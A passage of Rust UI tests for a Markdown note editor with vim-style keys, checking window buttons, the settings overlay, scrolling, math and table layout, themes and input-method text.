                numbers: Numbers::On,
                font_size,
                ..view(&mut editor, &mut top, false)
            };
            ui.layout_complete(&mut fonts, &mut numbered);
            let at = format!("at {scale}x, size {font_size}");

            let whole = |buffer: &Buffer| {
                let mut glyphs = buffer.layout_runs().flat_map(|run| run.glyphs.iter());
                glyphs.all(|glyph| glyph.x.fract() == 0.0 && glyph.w.fract() == 0.0)
            };
            assert!(whole(&ui.pane.body), "the note, {at}");
            assert!(
                whole(&ui.status_left) && whole(&ui.status_right),
                "the status, {at}"
            );

            let downs: Vec<f32> = ui.pane.gutter.iter().map(|(_, _, down)| *down).collect();
            assert_eq!(downs.len(), 6, "{at}");
            let apart: Vec<f32> = downs.windows(2).map(|pair| pair[1] - pair[0]).collect();
            assert!(
                apart.iter().all(|gap| (gap - ui.line_px()).abs() <= 1.0),
                "{at}: {apart:?}, a line being {}",
                ui.line_px()
            );
        }
    }

    #[test]
    fn the_window_has_a_bar_of_its_own_with_its_buttons() {
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        // With the system frame and one note, the window shows no tab bar.
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.tab_bar_height, 0.0);
        let rope = editor.rope().clone();
        assert_eq!(
            ui.hit(450.0, 4.0, &rope)
                .filter(|t| matches!(t, Target::Window(_))),
            None
        );

        ui.set_chrome(Some(Chrome::default()));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let bar = ui.tab_bar_height;
        assert!(bar >= 30.0 && ui.body_top > bar);
        let button = |ui: &Ui, wanted: Frame| {
            let found = ui
                .window_targets
                .iter()
                .find(|(_, target)| *target == Target::Window(wanted));
            found.map(|(rect, _)| *rect).expect("the window's button")
        };
        let (close, larger, away) = (
            button(&ui, Frame::Close),
            button(&ui, Frame::Maximize),
            button(&ui, Frame::Minimize),
        );
        assert_eq!(close[2], 900.0, "the close button is in the corner");
        assert!(
            away[2] <= larger[0] && larger[2] <= close[0],
            "in the usual order"
        );
        assert_eq!((close[1], close[3]), (0.0, bar));
        let middle = |rect: Rect| ((rect[0] + rect[2]) / 2.0, (rect[1] + rect[3]) / 2.0);
        let (x, y) = middle(close);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Window(Frame::Close)));
        assert_eq!(ui.chrome_images.len(), 4, "and the gear of the settings");
        let tab = find(&ui, &rope, &Target::Tab(0)).expect("the note's tab");
        assert!(tab.0 < away[0]);
        assert_eq!(
            ui.hit(450.0, bar / 2.0, &rope),
            Some(Target::Window(Frame::Drag))
        );
        assert_ne!(
            ui.hit(450.0, bar + 40.0, &rope),
            Some(Target::Window(Frame::Drag))
        );

        let before = ui.chrome_images[1].picture.clone();
        ui.set_chrome(Some(Chrome {
            maximized: true,
            fullscreen: false,
        }));
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_ne!(ui.chrome_images[1].picture.rgba, before.rgba);
        let mark = frame_glyph(FrameGlyph::Minimize, 10, 1, Rgba::rgb(9, 9, 9));
        let opaque = mark.rgba.chunks(4).filter(|pixel| pixel[3] == 255).count();
        let faint = mark.rgba.chunks(4).filter(|pixel| pixel[3] > 0).count();
        assert_eq!((opaque, faint), (10, 10));

        let names: Vec<String> = (0..30).map(|at| format!("a long name {at}")).collect();
        let mut many = View {
            tabs: names,
            active: 29,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut many);
        let shown = ui
            .chrome_targets
            .iter()
            .find(|(_, target)| *target == Target::Tab(29));
        let (rect, _) = shown.expect("the tab that is shown");
        assert!(rect[0] >= 0.0 && rect[2] <= away[0], "{rect:?}");
        let (x, y) = middle(*rect);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Tab(29)));
        let (x, y) = middle(away);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::Window(Frame::Minimize)));
    }

    #[test]
    fn the_settings_are_a_list_over_the_note_to_be_clicked() {
        use folio_app::page::{Row, Section, What};

        let row = |what, name, control| Row {
            what,
            name,
            about: "what it does",
            control,
        };
        let numbers = Control::Choice {
            options: vec!["Off", "On", "Relative"],
            chosen: 1,
        };
        let many = (0..30).map(|_| row(What::Spelling, "Spell check", Control::Switch(true)));
        let page = SettingsPage {
            vault: "notes".to_owned(),
            query: String::new(),
            sections: vec![
                Section {
                    title: "Appearance",
                    rows: vec![
                        row(What::Theme, "Theme", Control::Value("Nord".to_owned())),
                        row(What::FontSize, "Text size", Control::Number(15)),
                        row(What::Numbers, "Line numbers", numbers),
                        row(What::Rendered, "Rendered Markdown", Control::Switch(false)),
                    ],
                },
                Section {
                    title: "Writing",
                    rows: many.collect(),
                },
            ],
            selected: 0,
        };
        let overlay = Overlay::Settings(page.clone());
        let mut fonts = fonts();
        let mut editor = editor();
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 500, 1.0);
        ui.set_chrome(Some(Chrome::default()));
        let rope = editor.rope().clone();
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);

        let status = ui.bar_height();
        let frame = ui.overlay_frame.expect("the list is up");
        assert!(frame[0] > 0.0 && frame[2] < 900.0, "{frame:?}");
        assert!(
            frame[1] > ui.tab_bar_height && frame[3] <= 500.0 - status,
            "{frame:?}"
        );
        let theme = find(&ui, &rope, &Target::Setting(0)).expect("the first row");
        assert!(find(&ui, &rope, &Target::Setting(3)).is_some());
        let part = |ui: &Ui, row: usize, part: usize| {
            let wanted = Target::SettingPart(row, part);
            let found = ui
                .overlay_targets
                .iter()
                .find(|(_, target)| *target == wanted);
            found
                .map(|(rect, _)| *rect)
                .expect("a part of the row's control")
        };
        let (back, on) = (part(&ui, 0, 0), part(&ui, 0, 1));
        assert!(theme.0 < back[0] && back[2] < on[0], "{back:?} {on:?}");
        assert!(on[2] <= frame[2], "inside the box");
        let (x, y) = ((on[0] + on[2]) / 2.0, (on[1] + on[3]) / 2.0);
        assert_eq!(ui.hit(x, y, &rope), Some(Target::SettingPart(0, 1)));
        assert!(part(&ui, 1, 0)[0] < part(&ui, 1, 1)[0]);
        let options: Vec<Rect> = (0..3).map(|at| part(&ui, 2, at)).collect();
        assert!(options[0][2] <= options[1][0] && options[1][2] <= options[2][0]);
        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| *t == Target::SettingPart(3, 0))
        );
        assert!(ui.overlay_rounds.len() >= 4, "{}", ui.overlay_rounds.len());

        assert_eq!(
            ui.hit(frame[0] + 2.0, frame[1] + 2.0, &rope),
            Some(Target::Inside)
        );
        assert_eq!(ui.hit(4.0, 300.0, &rope), None);
        assert_eq!(ui.hit(450.0, 6.0, &rope), Some(Target::Window(Frame::Drag)));

        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| *t == Target::Setting(30))
        );
        let overlay = Overlay::Settings(SettingsPage {
            selected: 30,
            ..page.clone()
        });
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.page_scroll > 0.0);
        let frame = ui.overlay_frame.expect("the list is up");
        let chosen = ui
            .overlay_targets
            .iter()
            .find(|(_, t)| *t == Target::Setting(30));
        let (rect, _) = chosen.expect("the row chosen is in view");
        assert!(
            rect[1] >= frame[1] && rect[3] <= frame[3],
            "{rect:?} in {frame:?}"
        );
        let rows = ui
            .overlay_targets
            .iter()
            .filter(|(_, t)| matches!(t, Target::Setting(_)));
        assert!(rows.clone().all(|(rect, _)| rect[1] > frame[1] + status));
        assert!(rows.count() < 31, "not all of them at once");

        let overlay = Overlay::Settings(SettingsPage {
            query: "zzz".to_owned(),
            sections: Vec::new(),
            selected: 0,
            ..page
        });
        let mut shown = View {
            overlay: &overlay,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        assert!(ui.overlay_frame.is_some());
        assert!(
            !ui.overlay_targets
                .iter()
                .any(|(_, t)| matches!(t, Target::Setting(_)))
        );
    }

    #[test]
    fn the_settings_have_a_gear_and_the_side_panels_buttons_keep_inside_it() {
        let mut fonts = fonts();
        let mut editor = editor();
        let rope = editor.rope().clone();
        let panel = Panel::default();
        let tool = |target: &Target| {
            let command = Command::NewNote;
            let _ = command;
            matches!(
                target,
                Target::Command(Command::NewNote | Command::ManageNotes | Command::Settings)
            )
        };
        for (width, height, scale) in [
            (1040, 760, 1.0),
            (1040, 760, 2.0),
            (1040, 760, 1.5),
            (460, 400, 1.0),
            (420, 300, 2.0),
        ] {
            let mut top = 0;
            let mut ui = window(&mut fonts, width, height, scale);
            let mut beside = View {
                panel: Some(&panel),
                ..view(&mut editor, &mut top, true)
            };
            ui.layout(&mut fonts, &mut beside);
            let side = ui.side_width;
            assert!(side > 0.0);
            let tools: Vec<&(Rect, Target)> = (ui.chrome_targets.iter())
                .filter(|(rect, target)| tool(target) && rect[0] < side)
                .collect();
            assert!(!tools.is_empty(), "{width}x{height} at {scale}");
            for (rect, target) in &tools {
                assert!(
                    rect[0] >= 0.0 && rect[2] <= side,
                    "{target:?} at {rect:?} in a panel {side} wide ({width}x{height} at {scale})"
                );
            }
            let on_bar = |target: &Target| {
                let found = (ui.chrome_targets.iter()).find(|(rect, has)| {
                    has == target && rect[1] >= height as f32 - ui.bar_height()
                });
                found.map(|(rect, _)| *rect).expect("on the status line")
            };
            let gear = on_bar(&Target::Command(Command::Settings));
            let menu = on_bar(&Target::Menu);
            assert!(gear[2] <= menu[0] && gear[0] >= 0.0, "{gear:?} {menu:?}");
            let (x, y) = ((gear[0] + gear[2]) / 2.0, (gear[1] + gear[3]) / 2.0);
            assert_eq!(
                ui.hit(x, y, &rope),
                Some(Target::Command(Command::Settings))
            );
            let gears = ui.chrome_images.len();
            assert!(gears >= 1, "{gears}");
        }
        let mut top = 0;
        let mut ui = window(&mut fonts, 1040, 760, 1.0);
        let mut beside = View {
            panel: Some(&panel),
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut beside);
        let in_panel = |wanted: Command| {
            let found = (ui.chrome_targets.iter())
                .find(|(rect, has)| *has == Target::Command(wanted) && rect[2] <= ui.side_width);
            found.map(|(rect, _)| *rect)
        };
        let (new, notes, gear) = (
            in_panel(Command::NewNote).expect("New"),
            in_panel(Command::ManageNotes).expect("Notes"),
            in_panel(Command::Settings).expect("the gear"),
        );
        assert!(new[2] <= notes[0] && notes[2] <= gear[0]);
        assert_eq!(
            ui.chrome_images.len(),
            2,
            "one in the panel, one on the status line"
        );
        let mark = frame_glyph(FrameGlyph::Gear, 16, 1, Rgba::rgb(9, 9, 9));
        let at = |x: u32, y: u32| mark.rgba[((y * 16 + x) * 4 + 3) as usize];
        assert_eq!(at(8, 8), 0, "the hole");
        assert_eq!(at(4, 8), 255, "the wheel");
        assert_eq!(at(0, 0), 0, "outside it");
    }

    #[test]
    fn the_wheel_goes_up_past_a_picture_the_cursor_is_on() {
        let vault = std::env::temp_dir().join(format!("folio-gui-wheel-{}", std::process::id()));
        std::fs::create_dir_all(vault.join("assets")).unwrap();
        let file = std::fs::File::create(vault.join("assets/tall.png")).unwrap();
        let mut encoder = png::Encoder::new(file, 60, 220);
        encoder.set_color(png::ColorType::Rgba);
        encoder.set_depth(png::BitDepth::Eight);
        let mut writer = encoder.write_header().unwrap();
        writer
            .write_image_data(&[90u8, 160, 240, 255].repeat(60 * 220))
            .unwrap();
        writer.finish().unwrap();

        // With the cursor on the picture line, the line shows as source and the
        // picture has its own row.
        let mut text = String::new();
        (0..40).for_each(|at| text.push_str(&format!("line {at}\n")));
        text.push_str("![tall](../assets/tall.png)\n");
        (0..40).for_each(|at| text.push_str(&format!("after {at}\n")));
        let mut fonts = fonts();
        let mut ui = Ui::new(
            &mut fonts,
            Renderer::new(Some(&vault), || {}),
            700,
            420,
            1.0,
        );
        let mut editor = editor_with(&text);
        editor.feed("41G");
        assert_eq!(editor.line_col().0, 40);
        let mut top = 0;
        let still = |editor: &mut Editor, top: &mut usize| -> (String, usize) {
            let _ = (&editor, &top);
            (String::new(), 0)
        };
        let _ = still;
        ui.layout_complete(
            &mut fonts,
            &mut View {
                smooth: false,
                ..view_of("notes/a.md", &mut editor, &mut top)
            },
        );
        assert!(
            ui.pane
                .room
                .as_ref()
                .is_some_and(|room| room.picture.is_some())
        );
        let before = ui.pane.top_line;
        assert!(before > 20, "{before}");

        for _ in 0..8 {
            let mut shown = View {
                smooth: false,
                ..view_of("notes/a.md", &mut editor, &mut top)
            };
            ui.scroll_lines(&mut fonts, &mut shown, -2);
            ui.layout_complete(&mut fonts, &mut shown);
        }
        std::fs::remove_dir_all(&vault).ok();
        assert!(
            ui.pane.top_line + 10 < before,
            "the view went from line {before} to line {}",
            ui.pane.top_line
        );
        assert!(editor.line_col().0 < 40, "{}", editor.line_col().0);
    }

    #[test]
    fn a_theme_with_colours_of_its_own_has_its_labels_in_them() {
        for preset in folio_app::theme::PRESETS {
            let written =
                |(name, colour): &(&str, &str)| ((*name).to_owned(), (*colour).to_owned());
            let colours = Colours {
                name: preset.name.to_owned(),
                light: preset.light,
                set: preset.colours.iter().map(written).collect(),
            };
            let theme = Theme::of(&colours);
            for (name, said) in preset.colours {
                assert!(colour(said).is_some(), "{} {name}", preset.name);
            }
            if preset.colours.is_empty() {
                continue;
            }
            let said = |name: &str| {
                let found = preset.colours.iter().find(|(has, _)| *has == name);
                found
                    .and_then(|(_, said)| colour(said))
                    .expect("every colour is said")
            };
            assert_eq!(theme.background, said("background"));
            assert_eq!(theme.misspelled, said("misspelled"));
            assert_eq!(theme.labels[0].0, said("accent"));
            let near = |one: u8, other: u8| one.abs_diff(other) < 64;
            let (Rgba(r, g, b, _), Rgba(pr, pg, pb, _)) = (theme.labels[0].1, theme.background);
            assert!(near(r, pr) && near(g, pg) && near(b, pb), "{}", preset.name);
        }
        assert_eq!(Theme::of(&Colours::default()).labels, Theme::dark().labels);
    }

    #[test]
    fn the_view_can_be_scrolled_past_a_piece_the_cursor_is_in() {
        // The wheel moves the view top past the cursor line while the math
        // piece end is still in view.
        let mut text = "intro\n\n$$\na\n+ b\n+ c\n+ d\n+ e\n$$\n\n".to_owned();
        (0..60).for_each(|at| text.push_str(&format!("line {at}\n")));
        let mut fonts = fonts();
        let mut editor = editor_with(&text);
        editor.feed("3Gj");
        assert_eq!(editor.line_col().0, 3);
        let mut top = 0;
        let mut ui = window(&mut fonts, 700, 300, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        for _ in 0..4 {
            let mut still = View {
                smooth: false,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut still, 2);
        }
        assert!(ui.pane.top_line >= 4, "{}", ui.pane.top_line);
        assert!(editor.line_col().0 >= ui.pane.top_line);
    }

    #[test]
    fn a_last_line_taller_than_the_window_can_be_typed_to_the_end_of() {
        let words = "word ".repeat(700);
        let mut fonts = fonts();
        let mut editor = editor_with(words.trim_end());
        let mut top = 0;
        let mut ui = window(&mut fonts, 500, 300, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let rows = ui.pane.body.layout_runs().count();
        assert!(
            rows as f32 * ui.line_px() > 2.0 * ui.body_height,
            "{rows} rows"
        );
        editor.feed("$");
        let mut still = View {
            smooth: false,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut still);
        let (_, y) = cursor_point(&ui, &editor);
        let (from, to) = (ui.body_top, ui.body_top + ui.body_height);
        assert!(
            y > from && y < to,
            "the cursor is at {y}, the text {from} to {to}"
        );
        assert!(ui.pane.lift > 0.0, "the view has gone down into the line");
        editor.feed("0");
        let mut still = View {
            smooth: false,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut still);
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > from && y < to, "the cursor is at {y}");
        assert_eq!(ui.pane.lift, 0.0);
        for _ in 0..200 {
            let mut still = View {
                smooth: false,
                ..view(&mut editor, &mut top, true)
            };
            ui.scroll_lines(&mut fonts, &mut still, 3);
        }
        let tall = rows as f32 * ui.line_px();
        assert!(
            ui.pane.lift > 0.0 && ui.pane.lift <= tall - ui.body_height + 1.0,
            "{}",
            ui.pane.lift
        );
        ui.set_animated(true);
        editor.feed("$");
        for _ in 0..400 {
            ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
            if !ui.is_gliding() {
                break;
            }
        }
        assert!(!ui.is_gliding());
        let (_, y) = cursor_point(&ui, &editor);
        assert!(y > from && y < to, "the cursor is at {y}");
    }

    #[test]
    fn what_is_drawn_on_a_line_is_not_lost_under_the_cursor_or_a_selection() {
        let mut fonts = fonts();
        let long = "wraps around the edge of the column ".repeat(6);
        let text = format!("# Title\n\n- [ ] one\n- [x] two\n\nkeep ~~gone~~ this\n\n{long}\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        fn numbered<'a>(editor: &'a mut Editor, top: &'a mut usize) -> View<'a> {
            View {
                numbers: Numbers::On,
                smooth: false,
                ..view(editor, top, true)
            }
        }
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));

        let under = |ui: &Ui| {
            ui.pane
                .cursor_glyph
                .as_ref()
                .map(|(buffer, _)| buffer.lines[0].text().to_owned())
        };
        assert_eq!(under(&ui).as_deref(), Some("#"));
        editor.feed("l");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        assert_eq!(under(&ui), None);
        editor.feed("i");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        assert_eq!(under(&ui), None);
        editor.feed("<Esc>");

        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let cell = ui.advance_em * ui.font_px();
        let struck = |ui: &Ui| {
            let thin = |quad: &&Quad| quad.h == 1.0 && quad.color == ui.theme.dim;
            ui.quads.iter().find(thin).map(|quad| quad.w)
        };
        let wide = struck(&ui).expect("a line through it");
        assert!((wide - 4.0 * cell).abs() < 1.0, "{wide}");

        editor.feed("8G");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let band = |ui: &Ui| {
            ui.quads
                .iter()
                .find(|quad| quad.color == ui.theme.current_line)
                .copied()
        };
        let band = band(&ui).expect("a band on the cursor's line");
        let rows = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| run.line_i == 7)
            .count();
        assert!(rows >= 3, "{rows}");
        assert!(
            (band.h - rows as f32 * ui.line_px()).abs() < 1.0,
            "{} for {rows} rows",
            band.h
        );
        // A line number ends 1.5 character widths before the text.
        let numbers_end = ui.pane.body_left - 1.5 * ADVANCE_EM * ui.number_px();
        assert!(!ui.pane.gutter.is_empty());
        assert!(
            band.x >= numbers_end,
            "the band at {} and a number to {numbers_end}",
            band.x
        );

        // The cursor line shows as source, so the checked box is the one on the
        // other selected line.
        editor.feed("4GVk");
        ui.layout(&mut fonts, &mut numbered(&mut editor, &mut top));
        let last_selected = ui
            .quads
            .iter()
            .rposition(|quad| quad.color == ui.theme.selection);
        let ticked = ui
            .quads
            .iter()
            .position(|quad| quad.color == ui.theme.accent);
        let (selected, ticked) = (
            last_selected.expect("a selection"),
            ticked.expect("a ticked box"),
        );
        assert!(
            ticked > selected,
            "the box at {ticked}, the selection to {selected}"
        );
    }

    #[test]
    fn the_view_is_put_round_the_cursor_by_what_is_seen_not_by_counting_lines() {
        // Every line of this note wraps to several rows.
        let long = "wraps around the edge of the column ".repeat(5);
        let text: String = (0..40).map(|at| format!("{at} {long}\n")).collect();
        let mut fonts = fonts();
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        fn still<'a>(editor: &'a mut Editor, top: &'a mut usize) -> View<'a> {
            View {
                smooth: false,
                ..view(editor, top, true)
            }
        }
        editor.feed("20G");
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let tall = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| run.line_i == 0)
            .count() as f32
            * ui.line_px();
        assert!(tall >= 3.0 * ui.line_px());
        let middle = |ui: &Ui, editor: &Editor| {
            let (_, y) = cursor_point(ui, editor);
            y - ui.body_top
        };

        editor.feed("zz");
        ui.scroll(Scroll::Center);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let at = middle(&ui, &editor);
        assert!(
            (at - ui.body_height / 2.0).abs() <= tall,
            "at {at} of {}",
            ui.body_height
        );
        assert_eq!(ui.pane.lift, 0.0);
        ui.scroll(Scroll::Bottom);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        let foot = ui
            .pane
            .body
            .layout_runs()
            .filter(|run| ui.line_of(run.line_i) == Some(19));
        let foot = foot
            .map(|run| run.line_top + run.line_height)
            .fold(0.0, f32::max);
        assert!(
            foot <= ui.body_height + 0.5 && foot > ui.body_height - tall,
            "{foot}"
        );
        ui.scroll(Scroll::Top);
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        assert_eq!((ui.pane.top_line, ui.pane.lift), (19, 0.0));

        let before = ui.pane.top_line;
        editor.feed("L");
        let landed = editor.line_col().0;
        ui.layout(&mut fonts, &mut still(&mut editor, &mut top));
        assert_eq!(ui.pane.top_line, before, "the cursor went to line {landed}");
        assert!(landed > before);
    }

    #[test]
    fn math_that_does_not_fit_at_the_end_of_a_row_goes_to_the_next_whole() {
        let mut fonts = fonts();
        // The words end near the right edge of the text, so the formula does
        // not fit on that row.
        let words = "word ".repeat(15);
        let text = format!("top\n\n{words}$a^2 + b^2 = c^2 + d^2 + e^2$ and on.\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 760, 400, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(ui.images.len(), 1);
        let image = &ui.images[0];
        let rows: Vec<f32> = (ui.pane.body.layout_runs())
            .filter(|run| run.line_i == 2)
            .map(|run| run.line_top)
            .collect();
        assert!(rows.len() >= 2, "the paragraph is on {} rows", rows.len());
        let wide = image.picture.width as f32;
        assert!(
            image.x - ui.pane.body_left < 3.0,
            "at {} from {}",
            image.x,
            ui.pane.body_left
        );
        assert!(image.x + wide <= ui.pane.body_left + ui.pane.text_width + 1.0);
        assert!(
            image.y > ui.text_top() + rows[1] - 2.0,
            "{} on a row at {}",
            image.y,
            rows[1]
        );
        let laid = ui.pane.body.lines[2].text();
        assert!(laid.contains(ROOM) && !laid.contains('\u{a0}'), "{laid:?}");
    }

    #[test]
    fn the_menu_and_the_status_line_fit_a_small_window() {
        let mut fonts = fonts();
        let mut editor = editor_with("# Title\n\nsome words\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 480, 320, 1.0);
        ui.set_chrome(Some(Chrome::default()));
        let status = ui.bar_height();

        let menu = Overlay::Menu(Menu::new());
        let Overlay::Menu(listed) = &menu else {
            unreachable!()
        };
        let entries = listed.entries.len();
        let mut shown = View {
            overlay: &menu,
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut shown);
        let frame = ui.overlay_frame.expect("the menu is up");
        assert!(frame[1] >= ui.tab_bar_height, "{frame:?}");
        let rows = ui
            .overlay_targets
            .iter()
            .filter(|(_, t)| matches!(t, Target::MenuEntry(_)));
        assert_eq!(rows.clone().count(), entries);
        for (rect, _) in rows {
            assert!(
                rect[1] >= frame[1] && rect[3] <= 320.0 - status + 0.5,
                "{rect:?}"
            );
        }

        let said = |ui: &Ui| {
            (
                ui.status_left.lines[0].text().to_owned(),
                ui.status_right.lines[0].text().to_owned(),
            )
        };
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (left, right) = said(&ui);
        assert!(
            left.ends_with("a.md") && right.contains("words"),
            "{left:?} {right:?}"
        );
        editor.set_message(
            "This is a thing to be told that is a good deal longer than the room there is",
        );
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (left, right) = said(&ui);
        assert!(!right.contains("words"), "{right:?}");
        assert!(
            left.contains("This is a thing") && left.ends_with('\u{2026}'),
            "{left:?}"
        );
        let end = ui.status_left_x
            + ui.status_left
                .layout_runs()
                .next()
                .map_or(0.0, |run| run.line_w);
        assert!(end <= ui.status_right_x, "{end} past {}", ui.status_right_x);
        editor.feed("l");
        let mut deep = View {
            path: "reading/papers/of a year/A paper with a long name to it.md",
            ..view(&mut editor, &mut top, true)
        };
        ui.layout(&mut fonts, &mut deep);
        let (left, _) = said(&ui);
        assert!(
            left.contains('\u{2026}') && left.ends_with("name to it.md"),
            "{left:?}"
        );
    }

    #[test]
    fn what_an_input_method_is_composing_is_shown_where_it_will_go() {
        let mut fonts = fonts();
        let mut editor = editor_with("abc\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        editor.feed("A");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (x, y, tall) = ui.typing_at().expect("somewhere that typing goes");
        assert!(x > ui.pane.body_left && tall > 0.0);
        assert!(ui.ime_text.is_empty() && ui.ime_quads.is_empty());

        ui.set_preedit("\u{306b}\u{307b}\u{3093}");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let (buffer, placed) = &ui.ime_text[0];
        assert_eq!(buffer.lines[0].text(), "\u{306b}\u{307b}\u{3093}");
        assert_eq!((placed.x, placed.y), (x.round(), y));
        assert_eq!(ui.scene().layers.last().unwrap().texts.len(), 1);
        assert_eq!(editor.text(), "abc\n");

        ui.typing_at = Some(Typing {
            x: 615.0,
            y,
            tall,
            font_px: ui.font_px(),
        });
        ui.layout_preedit(&mut fonts);
        let (buffer, placed) = &ui.ime_text[0];
        let wide = buffer.layout_runs().next().map_or(0.0, |run| run.line_w);
        assert!(placed.x + wide <= 620.0 && placed.x >= 0.0, "{}", placed.x);

        ui.set_preedit("");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.ime_text.is_empty() && ui.ime_quads.is_empty());
        editor.feed("<Esc>");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert!(ui.typing_at().is_some());
    }

    #[test]
    fn math_that_is_wider_than_the_text_is_set_smaller_to_fit() {
        let mut fonts = fonts();
        let terms: Vec<String> = (1..=24).map(|n| format!("x_{{{n}}}")).collect();
        let long = terms.join(" + ");
        let text = format!("top\n\n$$\n{long}\n$$\n\nand ${long}$ in a line.\n");
        let mut editor = editor_with(&text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 520, 460, 1.0);
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        assert_eq!(
            ui.images.len(),
            2,
            "one that stands alone and one in a line"
        );
        for image in &ui.images {
            let wide = image.picture.width as f32;
            assert!(
                wide > ui.pane.text_width * 0.8,
                "{wide} of {}",
                ui.pane.text_width
            );
            assert!(image.x >= ui.pane.body_left - 1.0, "{}", image.x);
            assert!(
                image.x + wide <= ui.pane.body_left + ui.pane.text_width + 1.0,
                "{} wide at {}, in text {} wide from {}",
                wide,
                image.x,
                ui.pane.text_width,
                ui.pane.body_left
            );
        }
        let mut roomy = window(&mut fonts, 2400, 460, 1.0);
        let short = "top\n\n$$\nx_1 + x_2\n$$\n";
        let mut editor = editor_with(short);
        roomy.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let tall = roomy.images[0].picture.height;
        assert!(ui.images.iter().all(|image| image.picture.height < tall));
    }

    #[test]
    fn a_row_of_a_table_is_in_line_whatever_is_written_in_it() {
        let mut fonts = fonts();
        let text = "| Name | Word | Sum |\n|---|---|---|\n| plain | text | here |\n\
                    | emoji \u{1f600} | \u{65e5}\u{672c}\u{8a9e} | $x^2$ |\n\nafter\n";
        let mut editor = editor_with(text);
        let mut top = 0;
        let mut ui = window(&mut fonts, 900, 460, 1.0);
        // The cursor is below the table, so every table row is rendered.
        editor.feed("G");
        ui.layout_complete(&mut fonts, &mut view(&mut editor, &mut top, true));
        let bars = |ui: &Ui, row: usize| -> Vec<f32> {
            let run = ui
                .pane
                .body
                .layout_runs()
                .find(|run| run.line_i == row)
                .expect("a row");
            let text = ui.pane.body.lines[row].text();
            let bar = |glyph: &&glyphon::LayoutGlyph| text[glyph.start..glyph.end] == *"\u{2502}";
            let mut at: Vec<f32> = run.glyphs.iter().filter(bar).map(|glyph| glyph.x).collect();
            at.push(run.line_w);
            at
        };
        let (plain, mixed) = (bars(&ui, 2), bars(&ui, 3));
        assert!(plain.len() >= 4, "{plain:?}");
        assert_eq!(plain.len(), mixed.len(), "{plain:?} {mixed:?}");
        for (one, other) in plain.iter().zip(&mixed) {
            assert!((one - other).abs() < 0.75, "{plain:?} and {mixed:?}");
        }
    }

    #[test]
    fn typing_over_what_is_there_is_shown_as_that() {
        let mut fonts = fonts();
        let mut editor = editor_with("abcdef\n");
        let mut top = 0;
        let mut ui = window(&mut fonts, 620, 460, 1.0);
        let cursor = |ui: &Ui| {
            let found = ui
                .quads
                .iter()
                .rev()
                .find(|quad| quad.color == ui.theme.accent);
            found.copied().expect("a cursor")
        };
        editor.feed("i");
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let bar = cursor(&ui);
        assert!(bar.w <= 2.0 && bar.h > 10.0, "{bar:?}");
        assert!(ui.status_left.lines[0].text().contains("INSERT"));
        editor.feed("<Esc>R");
        assert!(editor.replacing());
        ui.layout(&mut fonts, &mut view(&mut editor, &mut top, true));
        let line = cursor(&ui);
        assert!(line.w > 5.0 && line.h <= 3.0, "{line:?}");
        assert!(line.y > bar.y + bar.h * 0.5, "{line:?} under {bar:?}");
        assert!(ui.status_left.lines[0].text().contains("REPLACE"));
        editor.feed("XY<Esc>");
        assert_eq!(editor.text(), "XYcdef\n");
